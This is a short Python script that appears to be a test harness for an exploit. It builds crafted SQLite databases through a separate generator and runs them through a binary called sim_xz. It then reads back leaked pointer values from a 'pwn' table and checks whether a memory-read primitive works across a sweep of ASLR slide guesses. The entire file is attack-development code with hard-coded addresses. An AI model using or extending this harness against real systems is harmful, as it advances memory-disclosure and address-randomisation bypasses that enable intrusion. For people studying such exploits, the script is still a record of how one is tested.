#!/usr/bin/env python3
import os, random, sqlite3, struct, subprocess
P0 = 0x1E41548F8; D = 2147483393; W = '/tmp/dyn-read'
def varint_value(b, k):
    v = 0
    while True:
        v = (v << 7) | (b[k] & 0x7f); k += 1
        if b[k - 1] < 0x80: break
    return v
def run(slide, k):
    P = P0 + slide; buf = bytearray(64); buf[0:8] = struct.pack('<Q', P)
    buf[0x18:0x20] = struct.pack('<Q', 0x7F1234567800); buf[0x20:0x28] = struct.pack('<Q', 0x7F1234573C00)
    open(W + '/s3_ptr.bin', 'wb').write(buf)
    subprocess.run(['python3', W + '/gen_read.py', W + '/base_2048.db', W + '/s3.db', str(k), '--static', '0x5353a0'],
                   env=dict(os.environ, QMODE='offset'), check=True, capture_output=True, cwd=W)
    try: os.remove(W + '/s3_out.db')
    except FileNotFoundError: pass
    p = subprocess.run([W + '/sim_xz', 'run', W + '/s3.db', W + '/s3_out.db'], env=dict(os.environ, XZ_FAKE_FILE=W + '/s3_ptr.bin'),
                       capture_output=True, cwd=W, timeout=60)
    if p.returncode != 0: return None
    con = sqlite3.connect(W + '/s3_out.db'); con.execute('PRAGMA writable_schema=ON')
    for (v,) in con.execute('select * from pwn'):
        if str(v).startswith('row:'): return (int(str(v)[4:]) - D) & 0xFFFFFFFFFFFFFFFF
    return None
rng = random.Random(7)
slides = [rng.randrange(0, 0xC000) * 0x4000 for _ in range(8)] + [0x006AC000, 0x1BEAC000, 0x00008000, 0x2BABC000]
out = open(W + '/sweep_clean.out', 'w')
for slide in slides:
    P = P0 + slide; b = P.to_bytes(8, 'little'); res = []
    for k in range(5):
        g = run(slide, k); exp = varint_value(b, k)
        res.append("%d:%s" % (k, 'rc' if g is None else ('ok' if g == exp else 'GARB(%X exp %X)' % (g, exp))))
    line = "slide=0x%08X b=%s  %s" % (slide, b.hex(), " ".join(res))
    out.write(line + "\n"); out.flush(); print(line, flush=True)
out.close()
